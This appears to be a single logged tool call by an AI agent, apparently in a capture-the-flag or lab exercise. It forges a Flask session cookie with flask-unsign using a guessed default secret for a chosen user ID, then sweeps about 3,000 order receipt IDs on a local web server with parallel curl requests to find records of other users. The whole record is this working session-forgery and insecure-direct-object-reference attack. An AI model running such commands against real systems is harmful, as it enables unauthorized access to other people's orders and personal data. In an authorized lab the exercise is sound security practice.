# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"T=$(flask-unsign --sign --cookie '{\"user_id\": 10032}' --secret 'your_secret_key'); seq 300000 303000 | xargs -P 30 -I{} sh -c 'r=$(curl -s -w \"%{http_code}:%{size_download}\" -H \"Cookie: session='$T'\" http://127.0.0.1:32768/order/{}/receipt); s=${r##*:}; [ \"$s\" != \"755\" ] \u0026\u0026 echo \"id={} $r\"' ; echo done-300k"},"identifier":"sweep_order_300k"}
```

